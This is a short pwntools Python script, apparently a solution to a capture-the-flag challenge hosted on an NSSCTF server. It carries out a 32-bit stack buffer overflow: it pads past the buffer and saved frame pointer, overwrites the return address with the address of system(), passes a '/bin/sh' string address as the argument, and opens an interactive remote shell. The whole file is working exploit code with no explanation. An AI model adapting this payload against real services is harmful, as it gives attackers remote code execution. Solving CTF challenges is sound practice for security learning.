from pwn import *

p = remote('node5.anna.nssctf.cn', '24382')
system_add = 0x08048512
bin_sh_add = 0x0804A024
offset = 0x48 + 4

# payload = b'a' * (0x48+4) + p32(system_add) + p32(bin_sh_add)
payload = flat(b'a' * 72, b'b' * 4, system_add, 0, bin_sh_add)
p.sendlineafter(b'NISACTF\n', payload)

p.interactive()
